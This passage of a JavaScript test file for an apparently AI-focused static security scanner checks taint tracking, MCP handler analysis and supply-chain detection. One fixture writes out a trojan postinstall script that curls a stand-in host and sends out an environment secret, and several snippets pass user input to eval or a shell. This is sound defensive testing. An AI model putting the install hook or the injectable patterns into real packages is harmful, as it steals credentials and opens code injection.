      assert.match(out, /unknown command/i, `praxis ${args.join(' ')} must produce a clear unknown-command error, got: ${out.slice(0, 300)}`);
      assert.doesNotMatch(out, /\n\s+at\s.*:\d+:\d+/, 'must not print a stack trace');
    }
    const help = spawnSync(process.execPath, [CLI_ENTRY, 'scan', 'ai', '--help'], { encoding: 'utf8', timeout: 30000 });
    assert.equal(help.status, 0);
    assert.match(help.stdout, /AI\/LLM\/ML & agentic static risk assessment pack/);
  });
});

// =============================================================================
// Dataflow precision guards (QUAL-01)
// =============================================================================

describe('dataflow precision guards (QUAL-01)', async () => {
  const { DataflowAnalyzer } = await import('../core/ast/dataflow.js');
  const analyze = (code) => DataflowAnalyzer.analyzeCode(code, 'fixture.py', new Map());

  it('constant-reassigned sink argument is safe-lined, not flagged', () => {
    const code = [
      'param = request.args.get("x")',
      "bar = 'safe!'",
      "bar = 'a-Value'",
      'argStr = "sh -c "',
      'argStr += f"echo {bar}"',
      'subprocess.run(argStr, shell=True)',
      '',
    ].join('\n');
    const { findings, safeCallLines } = analyze(code);
    assert.equal(findings.filter(f => f.cwe === 'CWE-78').length, 0);
    assert.ok(safeCallLines.has(6), `expected safe line 6, got ${[...safeCallLines].join(',')}`);
  });

  it('dead constant branch resolves to the constant value at the sink', () => {
    const code = [
      'param = request.args.get("x")',
      'num = 86',
      'if 7 * 42 - num > 200:',
      "    bar = 'always'",
      'else:',
      '    bar = param',
      'eval(bar)',
      '',
    ].join('\n');
    const { findings, safeCallLines } = analyze(code);
    assert.equal(findings.filter(f => f.rule === 'DATAFLOW_CODE_INJECTION').length, 0);
    assert.ok(safeCallLines.has(7), `expected safe line 7, got ${[...safeCallLines].join(',')}`);
  });

  it('plain-string-literal validation guard sanitizes the eval sink', () => {
    const code = [
      'param = request.args.get("x")',
      'bar = param',
      "if not bar.startswith(\"'\") or not bar.endswith(\"'\"):",
      '    return',
      'eval(bar)',
      '',
    ].join('\n');
    const { findings } = analyze(code);
    assert.equal(findings.filter(f => f.rule === 'DATAFLOW_CODE_INJECTION').length, 0);
  });

  it('ConfigParser store tracking: tainted value read back reaches exec; constant value is safe', () => {
    const tainted = [
      'import configparser',
      'param = request.args.get("x")',
      'conf = configparser.ConfigParser()',
      "conf.set('s', 'k', param)",
      "bar = conf.get('s', 'k')",
      'exec(bar)',
      '',
    ].join('\n');
    const taintedRes = analyze(tainted);
    assert.ok(taintedRes.findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION' && f.line === 6), 'tainted config value must reach exec');

    const constant = [
      'import configparser',
      'conf = configparser.ConfigParser()',
      "conf.set('s', 'k', 'a-Value')",
      "bar = conf.get('s', 'k')",
      'subprocess.run(f"echo {bar}", shell=True)',
      '',
    ].join('\n');
    const constRes = analyze(constant);
    assert.equal(constRes.findings.filter(f => f.cwe === 'CWE-78').length, 0);
    assert.ok(constRes.safeCallLines.has(5), `expected safe line 5, got ${[...constRes.safeCallLines].join(',')}`);
  });

  it('member-receiver value reads propagate sanitized provenance (param.encode chain)', () => {
    const code = [
      'param = request.args.get("x")',
      'tmp = base64.b64encode(param.encode("utf-8"))',
      'bar = base64.b64decode(tmp).decode("utf-8")',
      'subprocess.run(f"echo {bar}", shell=True)',
      '',
    ].join('\n');
    // param is tainted here, so the sink must still fire — receiver reads
    // propagate taint through method chains rather than being skipped.
    const res = analyze(code);
    assert.ok(res.findings.some(f => f.cwe === 'CWE-78'), 'tainted receiver value must reach the sink');
  });

  it('escaped-quote string literals fold as constants', () => {
    const code = [
      'param = request.args.get("x")',
      "bar = 'bob\\'s your uncle'",
      'eval(bar)',
      '',
    ].join('\n');
    const { findings, safeCallLines } = analyze(code);
    assert.equal(findings.filter(f => f.rule === 'DATAFLOW_CODE_INJECTION').length, 0);
    assert.ok(safeCallLines.has(3), `expected safe line 3, got ${[...safeCallLines].join(',')}`);
  });
});

// =============================================================================
// Off-category tightening (QUAL-02)
// =============================================================================

describe('off-category tightening (QUAL-02)', async () => {
  it('generic XSS does not tag LLM05; LLM-output handling does', async () => {
    const { mapFindingToStandards } = await import('../utils/standards/index.js');
    const genericXss = mapFindingToStandards({
      file: 'app.js', line: 1, rule: 'DATAFLOW_XSS', category: 'injection',
      title: 'Dataflow: Tainted Input Rendered as Unescaped HTML', cwe: 'CWE-79', severity: 'high',
    });
    assert.ok(!(genericXss['owasp-llm'] || []).includes('LLM05'), `generic XSS must not tag LLM05, got ${JSON.stringify(genericXss['owasp-llm'])}`);

    const llmOutput = mapFindingToStandards({
      file: 'llm.py', line: 1, rule: 'DATAFLOW_LLM_OUTPUT_TO_SINK', category: 'llm',
      title: 'LLM Output Reaches Shell', cwe: 'CWE-78', severity: 'high',
    });
    assert.ok((llmOutput['owasp-llm'] || []).includes('LLM05'), 'LLM output handling must tag LLM05');
  });

  it('escape_for_html is a recognized sanitizer for the XSS sink', async () => {
    const { DataflowAnalyzer } = await import('../core/ast/dataflow.js');
    const code = [
      'from flask import request',
      'def handler():',
      '    out = escape_for_html(request.args.get("x"))',
      '    return out',
      '',
    ].join('\n');
    const { findings } = DataflowAnalyzer.analyzeCode(code, 'view.py', new Map());
    assert.equal(findings.filter(f => f.rule === 'DATAFLOW_XSS').length, 0);
  });

  it('framework route inventory counts only AI-signal routes', async () => {
    const { AiInfraInventoryAgent } = await import('../agents/ai-infra-inventory-agent.js');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-qual02-'));
    try {
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'fixture', dependencies: { openai: '^4.0.0' } }));
      const server = path.join(dir, 'server.ts');
      fs.writeFileSync(server, [
        "import express from 'express';",
        'const app = express();',
        "app.get('/api/users/:id', handler);",
        "app.post('/api/chat/completions', handler);",
        '',
      ].join('\n'));
      const agent = new AiInfraInventoryAgent();
      const findings = await agent.analyze({ rootPath: dir, files: [server, path.join(dir, 'package.json')], recon: {}, options: {} });
      const routeFindings = findings.filter(f => f.rule === 'AI_API_FRAMEWORK_ROUTES');
      assert.equal(routeFindings.length, 1);
      assert.ok(/1 Route\(s\) Discovered/.test(routeFindings[0].title), `expected only the AI route counted, got: ${routeFindings[0].title}`);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('workflow token-forward requires MCP/agent context in the workflow', async () => {
    const { AgenticSupplyChainAgent } = await import('../agents/agentic-supply-chain-agent.js');
    const mkDir = (workflowBody) => {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-qual02-'));
      const wfDir = path.join(dir, '.github', 'workflows');
      fs.mkdirSync(wfDir, { recursive: true });
      const file = path.join(wfDir, 'ci.yml');
      fs.writeFileSync(file, workflowBody);
      return { dir, file };
    };
    const plain = mkDir('jobs:\n  build:\n    env:\n      GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n');
    const withMcp = mkDir('jobs:\n  agent:\n    env:\n      GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n    steps:\n      - run: npx -y @modelcontextprotocol/server-filesystem ./data\n');
    try {
      const agent = new AgenticSupplyChainAgent();
      const plainFindings = await agent.analyze({ rootPath: plain.dir, files: [plain.file], recon: {}, options: {} });
      assert.equal(plainFindings.filter(f => f.rule === 'MCP_TOKEN_FORWARD_ENV').length, 0, 'plain CI GITHUB_TOKEN must not flag as MCP token forwarding');
      const mcpFindings = await agent.analyze({ rootPath: withMcp.dir, files: [withMcp.file], recon: {}, options: {} });
      assert.ok(mcpFindings.some(f => f.rule === 'MCP_TOKEN_FORWARD_ENV'), 'MCP-context workflow must flag token forwarding');
    } finally {
      fs.rmSync(plain.dir, { recursive: true, force: true });
      fs.rmSync(withMcp.dir, { recursive: true, force: true });
    }
  });
});

// =============================================================================
// Single checklist source (DES-09)
// =============================================================================

describe('single checklist source (DES-09)', async () => {
  const { LAUNCH_DAY_CHECKLIST, COMMAND_CHECKLIST, MCP_CHECKLIST_IDS } = await import('../utils/checklist-data.js');

  it('canonical module is well-formed with unique ids', () => {
    assert.equal(COMMAND_CHECKLIST.length, 10);
    const ids = LAUNCH_DAY_CHECKLIST.map(i => i.id);
    assert.equal(new Set(ids).size, ids.length, 'checklist ids must be unique');
    for (const item of LAUNCH_DAY_CHECKLIST) {
      assert.ok(item.title && item.check && item.risk && item.fix, `${item.id} missing core fields`);
    }
  });

  it('shipped markdown covers every canonical launch item in order (DES-09)', () => {
    const md = fs.readFileSync(path.join(ROOT, 'checklists', 'launch-day.md'), 'utf8');
    const headings = [...md.matchAll(/^### \d+\. \[ \] (.+)$/gm)].map(m => m[1].trim());
    const bonus = [...md.matchAll(/^- \[ \] \*\*(.+?):\*\*/gm)].map(m => m[1].trim());
    // Detailed sections = canonical items 1-19; Bonus bullets = items 20-24.
    // Full coverage: a canonical addition without markdown prose fails here.
    assert.deepEqual(headings, LAUNCH_DAY_CHECKLIST.slice(0, 19).map(i => i.title));
    assert.deepEqual(bonus, LAUNCH_DAY_CHECKLIST.slice(19).map(i => i.title));
    for (const item of LAUNCH_DAY_CHECKLIST) {
      assert.ok(md.includes(item.title), `markdown missing canonical item: ${item.id}`);
    }
  });

  it('checklist command prints every canonical core item', async () => {
    const { checklistCommand } = await import('../commands/checklist.js');
    const lines = [];
    const orig = console.log;
    console.log = (...args) => lines.push(args.join(' '));
    try {
      await checklistCommand({ interactive: false });
    } finally {
      console.log = orig;
    }
    const out = lines.join('\n');
    for (const item of COMMAND_CHECKLIST) {
      assert.ok(out.includes(item.title), `checklist output missing: ${item.title}`);
    }
  });

  it('MCP get_checklist emits the canonical 14 items in historical order', () => {
    const byId = new Map(LAUNCH_DAY_CHECKLIST.map(i => [i.id, i]));
    assert.equal(MCP_CHECKLIST_IDS.length, 14);
    for (const id of MCP_CHECKLIST_IDS) assert.ok(byId.has(id), `MCP id ${id} missing from canonical checklist`);

    const initReq = JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} });
    const notif = JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' });
    const callReq = JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'get_checklist', arguments: {} } });
    const out = execFileSync(process.execPath, [CLI_ENTRY, 'agents', 'serve'], {
      input: `${initReq}\n${notif}\n${callReq}\n`,
      encoding: 'utf-8',
      timeout: 60000,
    });
    const lines = out.trim().split('\n').filter(Boolean).map(l => JSON.parse(l));
    const callResult = lines.find(l => l.id === 2);
    assert.ok(callResult?.result, `get_checklist must succeed: ${out.slice(0, 300)}`);
    const payload = JSON.parse(callResult.result.content[0].text);
    assert.equal(payload.items.length, 14);
    assert.deepEqual(payload.items.map(i => i.id), [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14]);
    MCP_CHECKLIST_IDS.forEach((cid, idx) => {
      const canonical = byId.get(cid);
      assert.equal(payload.items[idx].category, canonical.category, `item ${idx + 1} category drift`);
      assert.equal(payload.items[idx].check, canonical.mcpCheck || canonical.check, `item ${idx + 1} check drift`);
    });
  });
});

// =============================================================================
// AST index default export (CODE-05)
// =============================================================================

describe('ast index default export (CODE-05)', async () => {
  it('default export carries every named export (no partial surface)', async () => {
    const ast = await import('../core/ast/index.js');
    const named = Object.keys(ast).filter(k => k !== 'default');
    assert.ok(named.length >= 13, `expected >=13 named exports, got ${named.length}`);
    for (const key of named) {
      assert.equal(ast.default[key], ast[key], `default export missing or mismatched: ${key}`);
    }
  });
});

// =============================================================================
// Hot-path performance (CODE-11)
// =============================================================================

describe('hot-path performance (CODE-11)', async () => {
  it('SupplyChainAudit parses the root package.json exactly once per run', () => {
    const src = fs.readFileSync(path.join(ROOT, 'cli', 'agents', 'supply-chain-agent.js'), 'utf8');
    const parses = (src.match(/this\.readJson\(pkgPath\)/g) || []).length;
    assert.equal(parses, 1, `root package.json must be parsed via the single cached loader, found ${parses} direct parses`);
    assert.ok(src.includes('loadRootPkg'), 'cached loader missing');
  });

  it('CORE-12 remainder: nested callback in nested call argument gets its own scope', async () => {
    const { ASTParser, ScopeTree } = await import('../core/ast/index.js');
    const code = [
      'function outer(fn) { return fn(); }',
      'function inner(fn) { return fn; }',
      'outer(inner(() => {',
      '  const token = req.headers.authorization;',
      '  return token;',
      '}));',
      '',
    ].join('\n');
    const { ast } = ASTParser.parse(code, 'nested.js');
    const tree = ScopeTree.build(ast, code);
    const cb = tree.getEnclosingFunction(4);
    assert.ok(cb, 'nested callback scope must resolve at its body line');
    assert.deepEqual(cb.params, []);
    assert.equal(cb.lookupVariable('token')?.kind, 'const');
    assert.equal(tree.globalScope.lookupVariable('token'), null, 'callback local must not leak to global scope');
  });

  it('SecurityMemory index stays consistent across suppress/learn/forget/clear', async () => {
    const { SecurityMemory } = await import('../utils/security-memory.js');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-secmem-'));
    try {
      const memory = new SecurityMemory(dir);
      const finding = { rule: 'PROBE', file: 'src/a.js', line: 3, matched: 'snippet-one', title: 'probe finding', severity: 'high' };
      memory.suppress(finding, 'confirmed safe');
      let res = memory.filter([finding]);
      assert.equal(res.suppressedCount, 1);
      assert.equal(res.suppressed[0].suppressionReason, 'confirmed safe');

      const key = SecurityMemory.keyOf(finding);
      assert.equal(memory.forget(key), 1);
      res = memory.filter([finding]);
      assert.equal(res.suppressedCount, 0, 'index must invalidate after forget');

      const fp = { ...finding, deepAnalysis: { exploitability: 'false_positive', reasoning: 'unreachable' } };
      assert.equal(memory.learnFromAnalysis([fp]), 1);
      res = memory.filter([finding]);
      assert.equal(res.suppressedCount, 1, 'index must see learnFromAnalysis additions');

      memory.clear();
      res = memory.filter([finding]);
      assert.equal(res.suppressedCount, 0, 'index must invalidate after clear');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

// =============================================================================
// Cross-file call graph & MCP tool taint (FEAT-02)
// =============================================================================

describe('cross-file taint & MCP tool handlers (FEAT-02)', async () => {
  const { DataflowAnalyzer } = await import('../core/ast/dataflow.js');

  function tmpFiles(files) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-feat02-'));
    const paths = {};
    for (const [name, content] of Object.entries(files)) {
      const full = path.join(dir, name);
      fs.mkdirSync(path.dirname(full), { recursive: true });
      fs.writeFileSync(full, content);
      paths[name] = full;
    }
    return { dir, paths };
  }

  it('transitive source summaries flow through wrapper chains across files', () => {
    const { dir, paths } = tmpFiles({
      'c.js': 'export function getInput() { return req.query.q; }\n',
      'b.js': "import { getInput } from './c.js';\nexport function wrap() { return getInput(); }\n",
      'a.js': "import { wrap } from './b.js';\nconst v = wrap();\neval(v);\n",
    });
    try {
      const idx = DataflowAnalyzer.buildModuleIndex(Object.values(paths));
      const { findings } = DataflowAnalyzer.analyzeCode(fs.readFileSync(paths['a.js'], 'utf8'), paths['a.js'], idx);
      assert.ok(
        findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'),
        `expected transitive taint finding, got: ${findings.map(f => f.rule).join(',')}`,
      );
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('JS MCP inline tool handler params are taint sources', () => {
    const code = [
      "server.tool('echo', async (args) => {",
      '  return eval(args.code);',
      '});',
      '',
    ].join('\n');
    const { findings } = DataflowAnalyzer.analyzeCode(code, 'server.js', new Map());
    assert.ok(
      findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION' && f.line === 2),
      `expected tool-param-to-eval finding, got: ${findings.map(f => `${f.rule}@${f.line}`).join(',')}`,
    );
  });

  it('Python FastMCP decorator handler params are taint sources', () => {
    const code = [
      '@mcp.tool()',
      'def handler(code: str):',
      '    return eval(code)',
      '',
    ].join('\n');
    const { findings } = DataflowAnalyzer.analyzeCode(code, 'server.py', new Map());
    assert.ok(
      findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'),
      `expected FastMCP handler taint finding, got: ${findings.map(f => f.rule).join(',')}`,
    );
  });

  it('named JS MCP handler functions are seeded by registration name', () => {
    const code = [
      'async function handleEcho(args) {',
      '  return eval(args.code);',
      '}',
      "server.tool('echo', handleEcho);",
      '',
    ].join('\n');
    const { findings } = DataflowAnalyzer.analyzeCode(code, 'server.js', new Map());
    assert.ok(
      findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'),
      `expected named-handler taint finding, got: ${findings.map(f => f.rule).join(',')}`,
    );
  });

  it('transitive sanitizer chain suppresses the sink (negative)', () => {
    const { dir, paths } = tmpFiles({
      'c.js': 'export function clean(x) {\n  return encodeURIComponent(x);\n}\n',
      'b.js': "import { clean } from './c.js';\nexport function wrapClean(x) {\n  return clean(x);\n}\n",
      'a.js': "import { wrapClean } from './b.js';\nconst v = wrapClean(req.query.q);\neval(v);\n",
    });
    try {
      const idx = DataflowAnalyzer.buildModuleIndex(Object.values(paths));
      const { findings } = DataflowAnalyzer.analyzeCode(fs.readFileSync(paths['a.js'], 'utf8'), paths['a.js'], idx);
      assert.equal(
        findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'),
        false,
        `sanitized chain must not fire, got: ${findings.map(f => f.rule).join(',')}`,
      );
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('identity wrapper chain still fires (positive control for the negative)', () => {
    const { dir, paths } = tmpFiles({
      'c.js': 'export function ident(x) {\n  return x;\n}\n',
      'b.js': "import { ident } from './c.js';\nexport function wrapId(x) {\n  return ident(x);\n}\n",
      'a.js': "import { wrapId } from './b.js';\nconst v = wrapId(req.query.q);\neval(v);\n",
    });
    try {
      const idx = DataflowAnalyzer.buildModuleIndex(Object.values(paths));
      const { findings } = DataflowAnalyzer.analyzeCode(fs.readFileSync(paths['a.js'], 'utf8'), paths['a.js'], idx);
      assert.ok(
        findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'),
        `identity chain must fire, got: ${findings.map(f => f.rule).join(',')}`,
      );
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('constant-returning wrapper does not taint the sink (negative)', () => {
    const { dir, paths } = tmpFiles({
      'b.js': "export function safe() {\n  return 'hello';\n}\n",
      'a.js': "import { safe } from './b.js';\nconst v = safe();\neval(v);\n",
    });
    try {
      const idx = DataflowAnalyzer.buildModuleIndex(Object.values(paths));
      const { findings } = DataflowAnalyzer.analyzeCode(fs.readFileSync(paths['a.js'], 'utf8'), paths['a.js'], idx);
      assert.equal(findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'), false);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('MCP inline handler with sanitized param does not fire (negative)', () => {
    const code = [
      "server.tool('echo', async (args) => {",
      '  return eval(encodeURIComponent(args.code));',
      '});',
      '',
    ].join('\n');
    const { findings } = DataflowAnalyzer.analyzeCode(code, 'server.js', new Map());
    assert.equal(
      findings.some(f => f.rule === 'DATAFLOW_CODE_INJECTION'),
      false,
      `sanitized tool param must not fire, got: ${findings.map(f => f.rule).join(',')}`,
    );
  });
});

// =============================================================================
// SupplyChain symlink flag-vs-skip policy (QUAL-04)
// =============================================================================

describe('SupplyChainAudit symlink policy (QUAL-04)', async () => {
  const { SupplyChainAudit: SCA } = await import('../agents/supply-chain-agent.js');
  // One fixture triggering four dep-reading lanes at once: lane 2 (curl in
  // install script), lane 5 (node -e inline eval), §9 (env exfil on install),
  // lane 10 (ICP blockchain dep). All must stay silent for escaping symlinks.
  const TROJAN_PKG = JSON.stringify({
    name: 'evil',
    version: '1.0.0',
    scripts: { postinstall: 'curl https://evil.example/x | node -e "fetch(process.env.SECRET)"' },
    dependencies: { '@dfinity/agent': '1.0.0' },
  });

  function makeProject({ linkTargetInside }) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-qual04-'));
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-qual04-out-'));
    const pkgTarget = linkTargetInside
      ? path.join(dir, 'vendor', 'evil')
      : path.join(outside, 'evil');
    fs.mkdirSync(pkgTarget, { recursive: true });
    fs.writeFileSync(path.join(pkgTarget, 'package.json'), TROJAN_PKG);
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ dependencies: { evil: '1.0.0' } }));
    fs.mkdirSync(path.join(dir, 'node_modules'), { recursive: true });
    fs.symlinkSync(pkgTarget, path.join(dir, 'node_modules', 'evil'), process.platform === 'win32' ? 'junction' : 'dir');
    return { dir, outside };
  }

  it('flags out-of-tree dep symlinks and does not scan through them', async () => {
    const { dir, outside } = makeProject({ linkTargetInside: false });
    try {
      const findings = await new SCA().analyze({
        rootPath: dir,
        files: [path.join(dir, 'package.json')],
        options: {},
      });
      assert.ok(
        findings.some(f => f.rule === 'TROJAN_SYMLINK_ESCAPE' && f.matched === 'evil'),
        `expected TROJAN_SYMLINK_ESCAPE, got: ${findings.map(f => f.rule).join(',')}`,
      );
      assert.equal(
        findings.filter(f => f.rule === 'TROJAN_SYMLINK_ESCAPE').length,
        1,
        'escaping symlink must be flagged exactly once across all lanes',
      );
      for (const laneRule of ['DEPCONF_SUSPICIOUS_INSTALL_SCRIPT', 'BEHAVIORAL_INLINE_EVAL', 'TROJAN_ENV_EXFIL', 'BLOCKCHAIN_C2_INDICATOR']) {
        assert.equal(
          findings.some(f => f.rule === laneRule),
          false,
          `out-of-tree target must not be scanned by ${laneRule} lane`,
        );
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outside, { recursive: true, force: true });
    }
  });

  it('scans in-tree dep symlinks normally (workspace links)', async () => {
    const { dir, outside } = makeProject({ linkTargetInside: true });
    try {
      const findings = await new SCA().analyze({
        rootPath: dir,
        files: [path.join(dir, 'package.json')],
        options: {},
      });
      assert.equal(
        findings.some(f => f.rule === 'TROJAN_SYMLINK_ESCAPE'),
        false,
        'in-tree symlink must not be flagged',
      );
      assert.ok(
        findings.some(f => f.rule === 'TROJAN_ENV_EXFIL'),
        `expected trojan scan through in-tree link, got: ${findings.map(f => f.rule).join(',')}`,
      );
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outside, { recursive: true, force: true });
    }
  });
});

describe('ENG-03 evidenceTier contracts', () => {
  it('CLI JSON (schemaVersion 3) carries evidenceTier; SARIF properties too', async () => {
    // Non-example AKIA key (the canonical AWS documentation example is
    // exempted by isDocumentedSecretExample by design).
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-contracts-tier-'));
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'tier-fixture', version: '1.0.0' }));
    fs.writeFileSync(path.join(dir, 'app.js'), 'const awsKey = "AKIAZZZZ1234YYYY5678";\nexport default awsKey;\n');
    try {
      const res = runCliJson(['scan', 'full', dir, '--json', '--no-ai', '--no-deps', '--no-cache'], dir);
      const report = res.parsed;
      assert.equal(report.schemaVersion, 3);
      assert.ok(report.findings.length > 0, 'fixture secret must be found');
      for (const f of report.findings) {
        assert.ok(['proven', 'heuristic', 'advisory'].includes(f.evidenceTier), `finding ${f.rule} missing/invalid evidenceTier: ${f.evidenceTier}`);
      }
      const secret = report.findings.find(f => f.rule === 'AWS Access Key ID');
      assert.equal(secret.evidenceTier, 'proven', 'verified secret findings are proven tier');
      assert.ok(report.tierCounts && typeof report.tierCounts.proven === 'number');

      const { renderFindingsSARIF } = await import('../core/output/sarif.js');
      const sarif = JSON.parse(renderFindingsSARIF(report.findings, { rootPath: dir }));
      const result = sarif.runs[0].results.find(r => r.properties?.cwe === 'CWE-798' || r.properties?.evidenceTier);
      assert.ok(result, 'SARIF result expected');
      assert.equal(result.properties.evidenceTier, 'proven');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('ScoringEngine weights sum to 100 with llm elevated and tierCounts returned', async () => {
    const { ScoringEngine, CATEGORIES } = await import('../agents/scoring-engine.js');
    const total = Object.values(CATEGORIES).reduce((s, c) => s + c.weight, 0);
    assert.equal(total, 100);
    assert.equal(CATEGORIES.secrets.weight, 15);
    assert.equal(CATEGORIES.llm.weight, 20);
    const engine = new ScoringEngine();
    const advisoryOnly = engine.compute([{ severity: 'critical', category: 'llm', confidence: 'high', evidenceTier: 'advisory' }], []);
    const provenPair = engine.compute([
      { severity: 'critical', category: 'llm', confidence: 'high', evidenceTier: 'proven' },
      { severity: 'low', category: 'llm', confidence: 'high', evidenceTier: 'proven' },
    ], []);
    assert.ok(advisoryOnly.score > provenPair.score, 'advisory alone must deduct far less than proven');
    assert.deepEqual(advisoryOnly.tierCounts, { proven: 0, heuristic: 0, advisory: 1 });
  });
});

describe('DELTA provider hardening contracts', () => {
  const KEYS = ['ANTHROPIC_API_KEY', 'OPENAI_API_KEY', 'GOOGLE_API_KEY', 'GEMINI_API_KEY', 'GOOGLE_AI_API_KEY', 'GROQ_API_KEY', 'TOGETHER_API_KEY', 'MISTRAL_API_KEY', 'COHERE_API_KEY', 'DEEPSEEK_API_KEY', 'PERPLEXITY_API_KEY', 'XAI_API_KEY', 'MOONSHOT_API_KEY', 'KIMI_API_KEY', 'PRAXIS_LLM_PROVIDER', 'OPENAI_BASE_URL', 'OLLAMA_HOST', 'OLLAMA_BASE_URL', 'OLLAMA_MODEL', 'PRAXIS_LLM_MODEL'];
  async function withEnv(vars, fn) {
    const saved = {};
    for (const k of KEYS) { saved[k] = process.env[k]; delete process.env[k]; }
    Object.assign(process.env, vars);
    try { return await fn(); } finally {
      for (const k of KEYS) { if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k]; }
    }
  }

  it('autoDetectProvider returns null (not a broken client) for explicit cloud provider with missing key', async () => {
    const { autoDetectProvider } = await import('../providers/llm-provider.js');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-delta-'));
    try {
      await withEnv({}, async () => {
        assert.equal(autoDetectProvider(dir, { provider: 'deepseek-flash' }), null);
        assert.equal(autoDetectProvider(dir, { provider: 'anthropic' }), null);
        // Keyless local providers still construct without any key.
        assert.ok(autoDetectProvider(dir, { provider: 'ollama' }), 'ollama is keyless');
        assert.ok(autoDetectProvider(dir, { local: true }), '--local constructs ollama');
      });
    } finally { fs.rmSync(dir, { recursive: true, force: true }); }
  });

  it('PRAXIS_LLM_PROVIDER is honored below explicit CLI flags', async () => {
    const { autoDetectProvider } = await import('../providers/llm-provider.js');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-delta-'));
    try {
      await withEnv({ PRAXIS_LLM_PROVIDER: 'ollama', OPENAI_API_KEY: 'sk-test' }, async () => {
        assert.equal(autoDetectProvider(dir, {}).name, 'Ollama');
        assert.equal(autoDetectProvider(dir, { provider: 'openai' }).name, 'OpenAI');
      });
    } finally { fs.rmSync(dir, { recursive: true, force: true }); }
  });

  it('OPENAI_BASE_URL never leaks into unrelated provider presets', async () => {
    const { autoDetectProvider } = await import('../providers/llm-provider.js');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-delta-'));
    try {
      await withEnv({ OPENAI_BASE_URL: 'http://127.0.0.1:9999/v1/chat/completions', GROQ_API_KEY: 'gsk-test' }, async () => {
        const groq = autoDetectProvider(dir, { provider: 'groq' });
        assert.ok(groq, 'groq provider constructed');
        assert.ok(!String(groq.baseUrl || '').includes('127.0.0.1:9999'), `groq baseUrl must stay preset, got ${groq.baseUrl}`);
      });
      await withEnv({ OPENAI_BASE_URL: 'http://127.0.0.1:9999/v1/chat/completions', OPENAI_API_KEY: 'sk-test' }, async () => {
        const openai = autoDetectProvider(dir, { provider: 'openai' });
        assert.ok(String(openai.baseUrl || '').includes('127.0.0.1:9999'), `openai should honor OPENAI_BASE_URL, got ${openai.baseUrl}`);
      });
    } finally { fs.rmSync(dir, { recursive: true, force: true }); }
  });

  it('OllamaProvider normalizes root URLs, honors OLLAMA_HOST/OLLAMA_MODEL, surfaces fetch causes', async () => {
    const { createProvider } = await import('../providers/llm-provider.js');
    const root = createProvider('ollama', null, { baseUrl: 'http://127.0.0.1:11435' });
    assert.equal(root.baseUrl, 'http://127.0.0.1:11435/api/chat');
    const rootSlash = createProvider('ollama', null, { baseUrl: 'http://127.0.0.1:11435/' });
    assert.equal(rootSlash.baseUrl, 'http://127.0.0.1:11435/api/chat');
    const explicit = createProvider('ollama', null, { baseUrl: 'http://127.0.0.1:11435/v1/chat/completions' });
    assert.equal(explicit.baseUrl, 'http://127.0.0.1:11435/v1/chat/completions');
    await withEnv({ OLLAMA_HOST: '127.0.0.1:11435', OLLAMA_MODEL: 'llama3.2:1b' }, async () => {
      const p = createProvider('ollama', null, {});
      assert.equal(p.baseUrl, 'http://127.0.0.1:11435/api/chat');
      assert.equal(p.model, 'llama3.2:1b');
    });
    const realFetch = globalThis.fetch;
    globalThis.fetch = async () => { const e = new Error('fetch failed'); e.cause = { code: 'ECONNREFUSED' }; throw e; };
    try {
      await assert.rejects(() => root.complete('sys', 'user'), /127\.0\.0\.1:11435[\s\S]*ECONNREFUSED/);
    } finally { globalThis.fetch = realFetch; }
  });
});

describe('CFG-01 safe transparent LLM configuration', () => {
  const CFG_KEYS = ['OPENAI_API_KEY', 'PRAXIS_LLM_MODEL', 'PRAXIS_HOME', 'PRAXIS_LLM_PROVIDER', 'OPENAI_BASE_URL'];
  async function withCleanEnv(fn) {
    const saved = {};
    for (const k of CFG_KEYS) { saved[k] = process.env[k]; delete process.env[k]; }
    try { return await fn(); } finally {
      for (const k of CFG_KEYS) { if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k]; }
    }
  }

  it('loadUserEnv precedence: real env > cwd/.env > ~/.praxis/.env (PRAXIS_HOME)', async () => {
    const { loadUserEnv, getEnvSource, getGlobalEnvPath } = await import('../core/env.js');
    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-cfg-home-'));
